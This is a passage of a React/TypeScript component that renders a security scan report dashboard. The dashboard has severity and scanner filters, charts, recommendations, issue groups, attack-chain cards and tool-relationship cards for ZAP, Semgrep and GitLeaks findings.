                return 'bg-orange-100 dark:bg-orange-900/30 text-orange-700 dark:text-orange-300 border-orange-200 dark:border-orange-700'
            case 'MEDIUM':
                return 'bg-yellow-100 dark:bg-yellow-900/30 text-yellow-700 dark:text-yellow-300 border-yellow-200 dark:border-yellow-200'
            case 'LOW':
                return 'bg-blue-100 dark:bg-blue-900/30 text-blue-700 dark:text-blue-300 border-blue-200 dark:border-blue-700'
            default:
                return 'bg-gray-100 dark:bg-gray-900/30 text-gray-700 dark:text-gray-300 border-gray-200 dark:border-gray-700'
        }
    }

    const getScannerIcon = (scanner: string) => {
        switch (scanner) {
            case 'zap':
                return <Zap className="h-4 w-4 text-orange-600 dark:text-orange-400" />
            case 'semgrep':
                return <Search className="h-4 w-4 text-blue-600 dark:text-blue-400" />
            case 'gitleaks':
                return <Shield className="h-4 w-4 text-green-600 dark:text-green-400" />
            default:
                return <Bug className="h-4 w-4 text-gray-600 dark:text-gray-400" />
        }
    }

    const filteredFindings = findings.filter(finding => {
        const matchesSeverity = severityFilter === 'all' || finding.severity === severityFilter
        const matchesScanner = scannerFilter === 'all' || finding.scanner === scannerFilter
        const matchesSearch = searchTerm === '' ||
            (useEnglishText ? finding.english_title : finding.title).toLowerCase().includes(searchTerm.toLowerCase()) ||
            (useEnglishText ? finding.english_description : finding.description).toLowerCase().includes(searchTerm.toLowerCase())
        return matchesSeverity && matchesScanner && matchesSearch
    })

    const formatDuration = (seconds: number) => {
        const minutes = Math.floor(seconds / 60)
        const remainingSeconds = Math.floor(seconds % 60)
        return `${minutes}m ${remainingSeconds}s`
    }

    // Chart data
    const severityChartData = Object.entries(scanOverview.severity_breakdown).map(([severity, count]) => ({
        severity,
        count,
        fill: severity === 'HIGH' ? '#f97316' : severity === 'MEDIUM' ? '#eab308' : severity === 'LOW' ? '#3b82f6' : '#6b7280'
    }))

    const scannerChartData = [
        { name: 'ZAP', value: 9, fill: '#f97316' },
        { name: 'Semgrep', value: 6, fill: '#3b82f6' },
        { name: 'GitLeaks', value: 4, fill: '#10b981' }
    ]

    const riskTrendData = [
        { name: 'Week 1', risk: 3.2 },
        { name: 'Week 2', risk: 4.1 },
        { name: 'Week 3', risk: 3.8 },
        { name: 'Week 4', risk: 5.16 }
    ]

    // Helper function to parse recommendations
    const parseRecommendations = (recommendations: string[]) => {
        return recommendations.map((rec, index) => {
            // Split by numbered items (1., 2., etc.)
            const items = rec.split(/(?=\d+\.\s\*\*)/).filter(item => item.trim())
            return items.map((item, itemIndex) => {
                const lines = item.trim().split('\n').filter(line => line.trim())
                const titleMatch = lines[0]?.match(/\d+\.\s\*\*(.*?)\*\*:/)
                const title = titleMatch ? titleMatch[1].trim() : `Recommendation ${index + 1}.${itemIndex + 1}`

                const content = lines.slice(1).map(line => {
                    // Parse bullet points and technical steps
                    if (line.includes('**Action:**')) {
                        return { type: 'action', text: line.replace('**Action:**', '').trim() }
                    } else if (line.includes('**Technical Steps:**')) {
                        return { type: 'steps', text: line.replace('**Technical Steps:**', '').trim() }
                    } else if (line.includes('**Impact:**')) {
                        return { type: 'impact', text: line.replace('**Impact:**', '').trim() }
                    } else if (line.startsWith('*   ')) {
                        return { type: 'bullet', text: line.replace('*   ', '').trim() }
                    } else {
                        return { type: 'text', text: line.trim() }
                    }
                }).filter(item => item.text)

                return { title, content, priority: title.includes('CRITICAL') ? 'CRITICAL' : title.includes('HIGH') ? 'HIGH' : 'MEDIUM' }
            })
        }).flat()
    }

    const parsedRecommendations = parseRecommendations(scanOverview.recommendations)

    // Helper functions for right drawer
    const openRightDrawer = (type: 'finding' | 'group' | 'chain' | 'relationship', data: any) => {
        setRightDrawerContent({ type, data })
        setRightDrawerOpen(true)
    }

    const closeRightDrawer = () => {
        setRightDrawerOpen(false)
        setRightDrawerContent(null)
    }

    return (
        <CybersecurityLayout>
            <div className="h-full overflow-y-auto bg-slate-50 dark:bg-slate-900">
                <div className="min-h-full p-6">
                    {/* Header */}
                    <div className="mb-6">
                        <div className="flex items-center justify-between mb-4">
                            <div className="flex items-center space-x-3">
                                <Button
                                    variant="outline"
                                    size="sm"
                                    onClick={() => router.back()}
                                    className="border-slate-300 dark:border-slate-600 text-slate-700 dark:text-slate-300 hover:bg-slate-100 dark:hover:bg-slate-800"
                                >
                                    <ArrowLeft className="h-4 w-4 mr-2" />
                                    Back
                                </Button>
                                <div className="flex items-center space-x-2">
                                    <FileText className="h-6 w-6 text-green-600 dark:text-green-400" />
                                    <h1 className="text-2xl font-bold text-slate-900 dark:text-white">Security Report</h1>
                                </div>
                            </div>
                            <div className="flex items-center space-x-2">
                                <Button
                                    variant="outline"
                                    size="sm"
                                    className="border-slate-300 dark:border-slate-600 text-slate-700 dark:text-slate-300 hover:bg-slate-100 dark:hover:bg-slate-800"
                                >
                                    <Share2 className="h-4 w-4 mr-2" />
                                    Share
                                </Button>
                                <Button
                                    size="sm"
                                    className="bg-green-600 hover:bg-green-700 text-white"
                                >
                                    <Download className="h-4 w-4 mr-2" />
                                    Download PDF
                                </Button>
                            </div>
                        </div>

                        <div className="flex items-center space-x-4 text-sm text-slate-600 dark:text-slate-400">
                            <div className="flex items-center space-x-1">
                                <Calendar className="h-4 w-4" />
                                <span>Session: {sessionId.slice(0, 8)}...</span>
                            </div>
                            <div className="flex items-center space-x-1">
                                <Clock className="h-4 w-4" />
                                <span>Duration: {formatDuration(302)}</span>
                            </div>
                            <div className="flex items-center space-x-1">
                                <Shield className="h-4 w-4" />
                                <span>Risk Score: {scanOverview.risk_score}/10</span>
                            </div>
                        </div>
                    </div>

                    {/* Navigation Tabs */}
                    <div className="mb-6">
                        <div className="flex space-x-1 bg-slate-100 dark:bg-slate-800 rounded-lg p-1">
                            {[
                                { id: 'overview', label: 'Overview', icon: BarChart3 },
                                { id: 'findings', label: 'Findings', icon: Bug, count: findings.length },
                                { id: 'groups', label: 'Groups', icon: Target, count: groups.length },
                                { id: 'chains', label: 'Attack Chains', icon: Link, count: dependencyChains.length },
                                { id: 'relationships', label: 'Relationships', icon: Settings, count: dependencyRelationships.length }
                            ].map((tab) => {
                                const Icon = tab.icon
                                return (
                                    <button
                                        key={tab.id}
                                        onClick={() => setActiveTab(tab.id as any)}
                                        className={`flex items-center space-x-2 px-4 py-2 rounded-md text-sm font-medium transition-colors ${activeTab === tab.id
                                            ? 'bg-white dark:bg-slate-700 text-slate-900 dark:text-white shadow-sm'
                                            : 'text-slate-600 dark:text-slate-400 hover:text-slate-900 dark:hover:text-white'
                                            }`}
                                    >
                                        <Icon className="h-4 w-4" />
                                        <span>{tab.label}</span>
                                        {tab.count && (
                                            <span className="bg-slate-200 dark:bg-slate-600 text-slate-700 dark:text-slate-300 text-xs px-2 py-0.5 rounded-full">
                                                {tab.count}
                                            </span>
                                        )}
                                    </button>
                                )
                            })}
                        </div>
                    </div>

                    {/* Content Area */}
                    <div className="grid grid-cols-1 lg:grid-cols-3 gap-6">
                        {/* Main Content */}
                        <div className="lg:col-span-2">
                            {activeTab === 'overview' && (
                                <div className="space-y-6">
                                    {/* Risk Score & Severity Breakdown */}
                                    <div className="grid grid-cols-1 md:grid-cols-3 gap-6">
                                        <Card className="bg-white dark:bg-slate-800/80 border-slate-200 dark:border-slate-600">
                                            <div className="p-6">
                                                <div className="flex items-center justify-between mb-4">
                                                    <h3 className="text-lg font-semibold text-slate-900 dark:text-white">Risk Score</h3>
                                                    <Shield className="h-6 w-6 text-orange-600 dark:text-orange-400" />
                                                </div>
                                                <div className="text-center">
                                                    <div className="text-4xl font-bold text-orange-600 dark:text-orange-400 mb-2">
                                                        {scanOverview.risk_score}/10
                                                    </div>
                                                    <div className="w-full bg-slate-200 dark:bg-slate-600 rounded-full h-2">
                                                        <div
                                                            className={`bg-gradient-to-r from-red-500 to-orange-500 h-2 rounded-full ${(scanOverview.risk_score / 10) * 100 <= 20 ? 'w-1/5' :
                                                                (scanOverview.risk_score / 10) * 100 <= 40 ? 'w-2/5' :
                                                                    (scanOverview.risk_score / 10) * 100 <= 60 ? 'w-3/5' :
                                                                        (scanOverview.risk_score / 10) * 100 <= 80 ? 'w-4/5' : 'w-full'
                                                                }`}
                                                        ></div>
                                                    </div>
                                                </div>
                                            </div>
                                        </Card>

                                        <Card className="bg-white dark:bg-slate-800/80 border-slate-200 dark:border-slate-600">
                                            <div className="p-6">
                                                <h3 className="text-lg font-semibold text-slate-900 dark:text-white mb-4">Severity Breakdown</h3>
                                                <div className="space-y-3">
                                                    {Object.entries(scanOverview.severity_breakdown).map(([severity, count]) => (
                                                        <div key={severity} className="flex items-center justify-between">
                                                            <div className="flex items-center space-x-2">
                                                                <div className={`w-3 h-3 rounded-full ${severity === 'HIGH' ? 'bg-orange-500' :
                                                                    severity === 'MEDIUM' ? 'bg-yellow-500' :
                                                                        severity === 'LOW' ? 'bg-blue-500' : 'bg-gray-500'
                                                                    }`}></div>
                                                                <span className="text-slate-700 dark:text-slate-300 font-medium">{severity}</span>
                                                            </div>
                                                            <span className="text-slate-900 dark:text-white font-bold">{count}</span>
                                                        </div>
                                                    ))}
                                                </div>
                                            </div>
                                        </Card>

                                        <Card className="bg-white dark:bg-slate-800/80 border-slate-200 dark:border-slate-600">
                                            <div className="p-6">
                                                <h3 className="text-lg font-semibold text-slate-900 dark:text-white mb-4">Compliance Status</h3>
                                                <div className="space-y-3">
                                                    <div className="flex items-center justify-between">
                                                        <span className="text-slate-600 dark:text-slate-400 text-sm">OWASP Top 10</span>
                                                        <span className="text-red-600 dark:text-red-400 font-semibold text-sm">FAIL</span>
                                                    </div>
                                                    <div className="flex items-center justify-between">
                                                        <span className="text-slate-600 dark:text-slate-400 text-sm">CWE Most Dangerous</span>
                                                        <span className="text-orange-600 dark:text-orange-400 font-semibold text-sm">HIGH RISK</span>
                                                    </div>
                                                </div>
                                            </div>
                                        </Card>
                                    </div>

                                    {/* Sub-tabs for detailed sections */}
                                    <Card className="bg-white dark:bg-slate-800/80 border-slate-200 dark:border-slate-600">
                                        <div className="p-6">
                                            <div className="flex space-x-1 bg-slate-100 dark:bg-slate-800 rounded-lg p-1 mb-6">
                                                {[
                                                    { id: 'summary', label: 'Summary', icon: BarChart3 },
                                                    { id: 'critical', label: 'Critical Issues', icon: AlertTriangle },
                                                    { id: 'recommendations', label: 'Recommendations', icon: Shield },
                                                    { id: 'positive', label: 'Positive Aspects', icon: TrendingUp }
                                                ].map((tab) => {
                                                    const Icon = tab.icon
                                                    return (
                                                        <button
                                                            key={tab.id}
                                                            onClick={() => setOverviewSubTab(tab.id as any)}
                                                            className={`flex items-center space-x-2 px-4 py-2 rounded-md text-sm font-medium transition-colors ${overviewSubTab === tab.id
                                                                ? 'bg-white dark:bg-slate-700 text-slate-900 dark:text-white shadow-sm'
                                                                : 'text-slate-600 dark:text-slate-400 hover:text-slate-900 dark:hover:text-white'
                                                                }`}
                                                        >
                                                            <Icon className="h-4 w-4" />
                                                            <span>{tab.label}</span>
                                                        </button>
                                                    )
                                                })}
                                            </div>

                                            {/* Sub-tab Content */}
                                            {overviewSubTab === 'summary' && (
                                                <div className="space-y-6">
                                                    <Card className="bg-slate-50 dark:bg-slate-700/50 border-slate-200 dark:border-slate-600">
                                                        <div className="p-6">
                                                            <h3 className="text-lg font-semibold text-slate-900 dark:text-white mb-4">Executive Summary</h3>
                                                            <p className="text-slate-600 dark:text-slate-400 leading-relaxed">{scanOverview.executive_summary}</p>
                                                        </div>
                                                    </Card>
                                                    <Card className="bg-slate-50 dark:bg-slate-700/50 border-slate-200 dark:border-slate-600">
                                                        <div className="p-6">
                                                            <h3 className="text-lg font-semibold text-slate-900 dark:text-white mb-4">Technical Overview</h3>
                                                            <p className="text-slate-600 dark:text-slate-400 leading-relaxed">{scanOverview.technical_overview}</p>
                                                        </div>
                                                    </Card>
                                                </div>
                                            )}

                                            {overviewSubTab === 'critical' && (
                                                <div className="space-y-4">
                                                    {scanOverview.critical_issues.map((issue, index) => {
                                                        // Extract title and content from the issue string
                                                        const colonIndex = issue.indexOf(':')
                                                        const title = colonIndex > 0 ? issue.substring(0, colonIndex).trim() : `Critical Issue ${index + 1}`
                                                        const content = colonIndex > 0 ? issue.substring(colonIndex + 1).trim() : issue

                                                        return (
                                                            <Card key={index} className="bg-red-50 dark:bg-red-900/20 border-red-200 dark:border-red-700 hover:bg-red-100 dark:hover:bg-red-900/30 transition-colors">
                                                                <div className="p-6">
                                                                    <div className="flex items-start space-x-4">
                                                                        <div className="w-10 h-10 bg-red-100 dark:bg-red-900/30 rounded-full flex items-center justify-center flex-shrink-0">
                                                                            <AlertTriangle className="h-5 w-5 text-red-600 dark:text-red-400" />
                                                                        </div>
                                                                        <div className="flex-1">
                                                                            <h4 className="text-red-800 dark:text-red-200 font-semibold text-lg mb-3">{title}</h4>
                                                                            <p className="text-red-700 dark:text-red-300 text-sm leading-relaxed">{content}</p>
                                                                        </div>
                                                                    </div>
                                                                </div>
                                                            </Card>
                                                        )
                                                    })}
                                                </div>
                                            )}

                                            {overviewSubTab === 'recommendations' && (
                                                <div className="space-y-4">
                                                    {parsedRecommendations.map((rec, index) => (
                                                        <Card key={index} className="bg-green-50 dark:bg-green-900/20 border-green-200 dark:border-green-700">
                                                            <div className="p-6">
                                                                <div className="flex items-start space-x-4">
                                                                    <div className="w-10 h-10 bg-green-100 dark:bg-green-900/30 rounded-full flex items-center justify-center flex-shrink-0">
                                                                        <span className="text-green-600 dark:text-green-400 font-bold text-sm">{index + 1}</span>
                                                                    </div>
                                                                    <div className="flex-1">
                                                                        <div className="flex items-center space-x-3 mb-3">
                                                                            <h4 className="text-green-800 dark:text-green-200 font-semibold text-lg">{rec.title}</h4>
                                                                            <span className={`px-2 py-1 rounded-full text-xs font-semibold ${rec.priority === 'CRITICAL' ? 'bg-red-100 dark:bg-red-900/30 text-red-700 dark:text-red-300' :
                                                                                rec.priority === 'HIGH' ? 'bg-orange-100 dark:bg-orange-900/30 text-orange-700 dark:text-orange-300' :
                                                                                    'bg-yellow-100 dark:bg-yellow-900/30 text-yellow-700 dark:text-yellow-300'
                                                                                }`}>
                                                                                {rec.priority}
                                                                            </span>
                                                                        </div>
                                                                        <div className="space-y-3">
                                                                            {rec.content.map((item, itemIndex) => (
                                                                                <div key={itemIndex} className="text-green-700 dark:text-green-300 text-sm">
                                                                                    {item.type === 'action' && (
                                                                                        <div className="flex items-start space-x-2">
                                                                                            <span className="font-semibold text-green-800 dark:text-green-200">Action:</span>
                                                                                            <span>{item.text}</span>
                                                                                        </div>
                                                                                    )}
                                                                                    {item.type === 'steps' && (
                                                                                        <div className="flex items-start space-x-2">
                                                                                            <span className="font-semibold text-green-800 dark:text-green-200">Technical Steps:</span>
                                                                                            <span>{item.text}</span>
                                                                                        </div>
                                                                                    )}
                                                                                    {item.type === 'impact' && (
                                                                                        <div className="flex items-start space-x-2">
                                                                                            <span className="font-semibold text-green-800 dark:text-green-200">Impact:</span>
                                                                                            <span>{item.text}</span>
                                                                                        </div>
                                                                                    )}
                                                                                    {item.type === 'bullet' && (
                                                                                        <div className="flex items-start space-x-2">
                                                                                            <span className="text-green-600 dark:text-green-400 mt-1">•</span>
                                                                                            <span>{item.text}</span>
                                                                                        </div>
                                                                                    )}
                                                                                    {item.type === 'text' && (
                                                                                        <div>{item.text}</div>
                                                                                    )}
                                                                                </div>
                                                                            ))}
                                                                        </div>
                                                                    </div>
                                                                </div>
                                                            </div>
                                                        </Card>
                                                    ))}
                                                </div>
                                            )}

                                            {overviewSubTab === 'positive' && (
                                                <div className="space-y-4">
                                                    {scanOverview.positive_aspects.map((aspect, index) => (
                                                        <Card key={index} className="bg-blue-50 dark:bg-blue-900/20 border-blue-200 dark:border-blue-700">
                                                            <div className="p-6">
                                                                <div className="flex items-start space-x-4">
                                                                    <div className="w-10 h-10 bg-blue-100 dark:bg-blue-900/30 rounded-full flex items-center justify-center flex-shrink-0">
                                                                        <TrendingUp className="h-5 w-5 text-blue-600 dark:text-blue-400" />
                                                                    </div>
                                                                    <div className="flex-1">
                                                                        <h4 className="text-blue-800 dark:text-blue-200 font-semibold text-lg mb-2">Positive Aspect {index + 1}</h4>
                                                                        <p className="text-blue-700 dark:text-blue-300 text-sm leading-relaxed">{aspect}</p>
                                                                    </div>
                                                                </div>
                                                            </div>
                                                        </Card>
                                                    ))}
                                                </div>
                                            )}
                                        </div>
                                    </Card>
                                </div>
                            )}

                            {activeTab === 'findings' && (
                                <div className="space-y-4">
                                    {/* Filters */}
                                    <Card className="bg-white dark:bg-slate-800/80 border-slate-200 dark:border-slate-600">
                                        <div className="p-4">
                                            <div className="flex items-center justify-between mb-4">
                                                <h3 className="text-lg font-semibold text-slate-900 dark:text-white">Security Findings</h3>
                                                <div className="flex items-center space-x-3">
                                                    <div className="flex items-center space-x-2">
                                                        <span className="text-sm text-slate-600 dark:text-slate-400">English Text:</span>
                                                        <button
                                                            onClick={() => setUseEnglishText(!useEnglishText)}
                                                            className={`relative inline-flex h-6 w-11 items-center rounded-full transition-colors ${useEnglishText ? 'bg-blue-600' : 'bg-slate-300 dark:bg-slate-600'
                                                                }`}
                                                            aria-label={`Toggle English text ${useEnglishText ? 'off' : 'on'}`}
                                                            title={`Toggle English text ${useEnglishText ? 'off' : 'on'}`}
                                                        >
                                                            <span
                                                                className={`inline-block h-4 w-4 transform rounded-full bg-white transition-transform ${useEnglishText ? 'translate-x-6' : 'translate-x-1'
                                                                    }`}
                                                            />
                                                        </button>
                                                    </div>
                                                    <Button
                                                        variant="outline"
                                                        size="sm"
                                                        onClick={() => setShowFilters(!showFilters)}
                                                        className="border-slate-300 dark:border-slate-600 text-slate-700 dark:text-slate-300"
                                                    >
                                                        <Filter className="h-4 w-4 mr-2" />
                                                        Filters
                                                    </Button>
                                                </div>
                                            </div>

                                            {showFilters && (
                                                <div className="grid grid-cols-1 md:grid-cols-3 gap-4 mb-4">
                                                    <div>
                                                        <label className="block text-sm font-medium text-slate-700 dark:text-slate-300 mb-2">Severity</label>
                                                        <select
                                                            value={severityFilter}
                                                            onChange={(e) => setSeverityFilter(e.target.value)}
                                                            className="w-full px-3 py-2 border border-slate-300 dark:border-slate-600 rounded-lg bg-white dark:bg-slate-700 text-slate-900 dark:text-white"
                                                            aria-label="Filter by severity"
                                                        >
                                                            <option value="all">All Severities</option>
                                                            <option value="CRITICAL">Critical</option>
                                                            <option value="HIGH">High</option>
                                                            <option value="MEDIUM">Medium</option>
                                                            <option value="LOW">Low</option>
                                                        </select>
                                                    </div>
                                                    <div>
                                                        <label className="block text-sm font-medium text-slate-700 dark:text-slate-300 mb-2">Scanner</label>
                                                        <select
                                                            value={scannerFilter}
                                                            onChange={(e) => setScannerFilter(e.target.value)}
                                                            className="w-full px-3 py-2 border border-slate-300 dark:border-slate-600 rounded-lg bg-white dark:bg-slate-700 text-slate-900 dark:text-white"
                                                            aria-label="Filter by scanner"
                                                        >
                                                            <option value="all">All Scanners</option>
                                                            <option value="zap">ZAP</option>
                                                            <option value="semgrep">Semgrep</option>
                                                            <option value="gitleaks">GitLeaks</option>
                                                        </select>
                                                    </div>
                                                    <div>
                                                        <label className="block text-sm font-medium text-slate-700 dark:text-slate-300 mb-2">Search</label>
                                                        <div className="relative">
                                                            <Search className="absolute left-3 top-1/2 transform -translate-y-1/2 h-4 w-4 text-slate-400" />
                                                            <input
                                                                type="text"
                                                                placeholder="Search findings..."
                                                                value={searchTerm}
                                                                onChange={(e) => setSearchTerm(e.target.value)}
                                                                className="w-full pl-10 pr-3 py-2 border border-slate-300 dark:border-slate-600 rounded-lg bg-white dark:bg-slate-700 text-slate-900 dark:text-white"
                                                            />
                                                        </div>
                                                    </div>
                                                </div>
                                            )}

                                            <div className="text-sm text-slate-600 dark:text-slate-400">
                                                Showing {filteredFindings.length} of {findings.length} findings
                                            </div>
                                        </div>
                                    </Card>

                                    {/* Findings List */}
                                    <div className="space-y-4">
                                        {filteredFindings.map((finding) => (
                                            <Card
                                                key={finding.id}
                                                className="bg-white dark:bg-slate-800/80 border-slate-200 dark:border-slate-600 hover:bg-slate-50 dark:hover:bg-slate-700/80 transition-colors"
                                            >
                                                <div className="p-6">
                                                    <div className="flex items-start justify-between mb-4">
                                                        <div className="flex-1">
                                                            <div className="flex items-center space-x-3 mb-3">
                                                                <div className="w-8 h-8 bg-blue-100 dark:bg-blue-900/30 rounded-lg flex items-center justify-center">
                                                                    {getScannerIcon(finding.scanner)}
                                                                </div>
                                                                <h4 className="text-slate-900 dark:text-white font-semibold text-lg">{useEnglishText ? finding.english_title : finding.title}</h4>
                                                            </div>
                                                            <p className="text-slate-600 dark:text-slate-400 text-sm mb-4 leading-relaxed">{useEnglishText ? finding.english_description : finding.description}</p>

                                                            {/* File/URL Information */}
                                                            <div className="grid grid-cols-1 md:grid-cols-2 gap-3 mb-4">
                                                                {finding.file && (
                                                                    <div className="flex items-center space-x-2 p-2 bg-slate-100 dark:bg-slate-700 rounded-lg">
                                                                        <FileText className="h-4 w-4 text-slate-500 dark:text-slate-400" />
                                                                        <span className="text-xs text-slate-600 dark:text-slate-300 font-mono">{finding.file}</span>
                                                                    </div>
                                                                )}
                                                                {finding.url && (
                                                                    <div className="flex items-center space-x-2 p-2 bg-slate-100 dark:bg-slate-700 rounded-lg">
                                                                        <ExternalLink className="h-4 w-4 text-slate-500 dark:text-slate-400" />
                                                                        <span className="text-xs text-slate-600 dark:text-slate-300 font-mono">{finding.url}</span>
                                                                    </div>
                                                                )}
                                                            </div>

                                                            {/* Instances Count */}
                                                            {finding.instances && finding.instances.length > 0 && (
                                                                <div className="flex items-center space-x-2 mb-4">
                                                                    <Target className="h-4 w-4 text-orange-500" />
                                                                    <span className="text-sm text-slate-600 dark:text-slate-400">
                                                                        {finding.instances.length} instance{finding.instances.length > 1 ? 's' : ''} found
                                                                    </span>
                                                                </div>
                                                            )}

                                                            {/* Category */}
                                                            <div className="flex items-center space-x-2">
                                                                <span className="text-xs text-slate-500 dark:text-slate-400">Category:</span>
                                                                <span className="text-xs text-slate-700 dark:text-slate-300 bg-slate-100 dark:bg-slate-700 px-2 py-1 rounded">{finding.category}</span>
                                                            </div>
                                                        </div>
                                                        <div className="flex flex-col items-end space-y-3">
                                                            <div className={`px-3 py-1 rounded-full border ${getSeverityColor(finding.severity)}`}>
                                                                <span className="text-xs font-semibold">{finding.severity}</span>
                                                            </div>
                                                            <Button
                                                                variant="outline"
                                                                size="sm"
                                                                onClick={() => openRightDrawer('finding', finding)}
                                                                className="border-blue-600 dark:border-blue-400 text-blue-600 dark:text-blue-400 hover:bg-blue-50 dark:hover:bg-blue-900/20"
                                                            >
                                                                <Eye className="h-4 w-4 mr-2" />
                                                                View Details
                                                            </Button>
                                                        </div>
                                                    </div>
                                                </div>
                                            </Card>
                                        ))}
                                    </div>
                                </div>
                            )}

                            {activeTab === 'groups' && (
                                <div className="space-y-4">
                                    <Card className="bg-white dark:bg-slate-800/80 border-slate-200 dark:border-slate-600">
                                        <div className="p-4">
                                            <h3 className="text-lg font-semibold text-slate-900 dark:text-white mb-4">Issue Groups</h3>
                                            <div className="space-y-4">
                                                {groups.map((group) => (
                                                    <Card
                                                        key={group.group_id}
                                                        className="bg-slate-50 dark:bg-slate-700/50 border-slate-200 dark:border-slate-600 hover:bg-slate-100 dark:hover:bg-slate-600/50 transition-colors"
                                                    >
                                                        <div className="p-6">
                                                            <div className="flex items-start justify-between mb-4">
                                                                <div className="flex-1">
                                                                    <div className="flex items-center space-x-3 mb-3">
                                                                        <div className="w-8 h-8 bg-purple-100 dark:bg-purple-900/30 rounded-lg flex items-center justify-center">
                                                                            <Users className="h-4 w-4 text-purple-600 dark:text-purple-400" />
                                                                        </div>
                                                                        <h4 className="text-slate-900 dark:text-white font-semibold text-lg">{group.group_title}</h4>
                                                                    </div>
                                                                    <p className="text-slate-600 dark:text-slate-400 text-sm mb-4 leading-relaxed">{group.group_description}</p>

                                                                    {/* Group Stats */}
                                                                    <div className="grid grid-cols-1 md:grid-cols-3 gap-3 mb-4">
                                                                        <div className="flex items-center space-x-2 p-2 bg-slate-100 dark:bg-slate-700 rounded-lg">
                                                                            <Target className="h-4 w-4 text-blue-500" />
                                                                            <span className="text-sm text-slate-600 dark:text-slate-300">{group.total_findings} findings</span>
                                                                        </div>
                                                                        <div className="flex items-center space-x-2 p-2 bg-slate-100 dark:bg-slate-700 rounded-lg">
                                                                            <AlertCircle className="h-4 w-4 text-orange-500" />
                                                                            <span className="text-sm text-slate-600 dark:text-slate-300">{group.remediation_priority} priority</span>
                                                                        </div>
                                                                        <div className="flex items-center space-x-2 p-2 bg-slate-100 dark:bg-slate-700 rounded-lg">
                                                                            <Clock className="h-4 w-4 text-green-500" />
                                                                            <span className="text-sm text-slate-600 dark:text-slate-300">{group.estimated_fixing_time}</span>
                                                                        </div>
                                                                    </div>

                                                                    {/* Severity Distribution */}
                                                                    <div className="flex items-center space-x-2">
                                                                        <span className="text-xs text-slate-500 dark:text-slate-400">Severity:</span>
                                                                        <div className="flex items-center space-x-2">
                                                                            {Object.entries(group.severity_distribution).map(([severity, count]) => (
                                                                                <span key={severity} className={`px-2 py-1 rounded text-xs font-semibold ${getSeverityColor(severity)}`}>
                                                                                    {severity}: {count}
                                                                                </span>
                                                                            ))}
                                                                        </div>
                                                                    </div>
                                                                </div>
                                                                <div className="flex flex-col items-end space-y-3">
                                                                    <div className={`px-3 py-1 rounded-full border ${getSeverityColor(group.overall_severity)}`}>
                                                                        <span className="text-xs font-semibold">{group.overall_severity}</span>
                                                                    </div>
                                                                    <Button
                                                                        variant="outline"
                                                                        size="sm"
                                                                        onClick={() => openRightDrawer('group', group)}
                                                                        className="border-purple-600 dark:border-purple-400 text-purple-600 dark:text-purple-400 hover:bg-purple-50 dark:hover:bg-purple-900/20"
                                                                    >
                                                                        <Eye className="h-4 w-4 mr-2" />
                                                                        View Details
                                                                    </Button>
                                                                </div>
                                                            </div>
                                                        </div>
                                                    </Card>
                                                ))}
                                            </div>
                                        </div>
                                    </Card>
                                </div>
                            )}

                            {activeTab === 'chains' && (
                                <div className="space-y-4">
                                    <Card className="bg-white dark:bg-slate-800/80 border-slate-200 dark:border-slate-600">
                                        <div className="p-4">
                                            <h3 className="text-lg font-semibold text-slate-900 dark:text-white mb-4">Attack Chains</h3>
                                            <div className="space-y-4">
                                                {dependencyChains.map((chain) => (
                                                    <Card
                                                        key={chain.chain_id}
                                                        className="bg-red-50 dark:bg-red-900/20 border-red-200 dark:border-red-700 hover:bg-red-100 dark:hover:bg-red-900/30 transition-colors cursor-pointer"
                                                        onClick={() => setSelectedChain(chain)}
                                                    >
                                                        <div className="p-4">
                                                            <div className="flex items-start justify-between mb-3">
                                                                <div className="flex-1">
                                                                    <h4 className="text-red-900 dark:text-red-300 font-semibold mb-2">{chain.chain_title}</h4>
                                                                    <p className="text-red-700 dark:text-red-400 text-sm mb-2">{chain.chain_description || "Critical attack chain combining multiple vulnerabilities"}</p>
                                                                    <div className="flex items-center space-x-4 text-xs text-red-600 dark:text-red-400">
                                                                        <span>{chain.finding_ids.length} findings</span>
                                                                        <span>Priority: {chain.remediation_priority}</span>
                                                                        <span>Complexity: {chain.complexity_score}</span>
                                                                    </div>
                                                                </div>
                                                                <div className="px-3 py-1 rounded-full border border-red-300 dark:border-red-600 bg-red-100 dark:bg-red-900/30">
                                                                    <span className="font-semibold text-sm text-red-700 dark:text-red-300">CHAIN</span>
                                                                </div>
                                                            </div>
                                                            <div className="bg-red-100 dark:bg-red-900/30 rounded-lg p-3">
                                                                <p className="text-red-800 dark:text-red-200 text-sm font-medium mb-1">Potential Impact:</p>
                                                                <p className="text-red-700 dark:text-red-300 text-sm">{chain.potential_impact}</p>
                                                            </div>
                                                        </div>
                                                    </Card>
                                                ))}
                                            </div>
                                        </div>
                                    </Card>
                                </div>
                            )}

                            {activeTab === 'relationships' && (
                                <div className="space-y-4">
                                    <Card className="bg-white dark:bg-slate-800/80 border-slate-200 dark:border-slate-600">
                                        <div className="p-4">
                                            <h3 className="text-lg font-semibold text-slate-900 dark:text-white mb-4">Dependency Relationships</h3>
                                            <div className="space-y-4">
                                                {dependencyRelationships.map((relationship) => (
                                                    <Card
                                                        key={relationship.relationship_id}
                                                        className="bg-orange-50 dark:bg-orange-900/20 border-orange-200 dark:border-orange-700 hover:bg-orange-100 dark:hover:bg-orange-900/30 transition-colors cursor-pointer"
                                                        onClick={() => setSelectedRelationship(relationship)}
                                                    >
                                                        <div className="p-4">
                                                            <div className="flex items-start justify-between mb-3">
                                                                <div className="flex-1">
                                                                    <h4 className="text-orange-900 dark:text-orange-300 font-semibold mb-2">
                                                                        {relationship.source_tool.toUpperCase()} → {relationship.target_tool.toUpperCase()}
                                                                    </h4>
                                                                    <p className="text-orange-700 dark:text-orange-400 text-sm mb-2">{relationship.description}</p>
                                                                    <div className="flex items-center space-x-4 text-xs text-orange-600 dark:text-orange-400">
                                                                        <span>Type: {relationship.relationship_type}</span>
                                                                        <span>Strength: {relationship.strength}</span>
                                                                    </div>
                                                                </div>
                                                                <div className="px-3 py-1 rounded-full border border-orange-300 dark:border-orange-600 bg-orange-100 dark:bg-orange-900/30">
                                                                    <span className="font-semibold text-sm text-orange-700 dark:text-orange-300">RELATIONSHIP</span>
                                                                </div>
                                                            </div>
                                                            <div className="bg-orange-100 dark:bg-orange-900/30 rounded-lg p-3">
                                                                <p className="text-orange-800 dark:text-orange-200 text-sm font-medium mb-2">Evidence:</p>
                                                                <ul className="text-orange-700 dark:text-orange-300 text-sm space-y-1">
                                                                    {relationship.evidence.map((evidence, index) => (
                                                                        <li key={index} className="flex items-start space-x-2">
                                                                            <span className="text-orange-500 dark:text-orange-400 mt-1">•</span>
                                                                            <span>{evidence}</span>
                                                                        </li>
                                                                    ))}
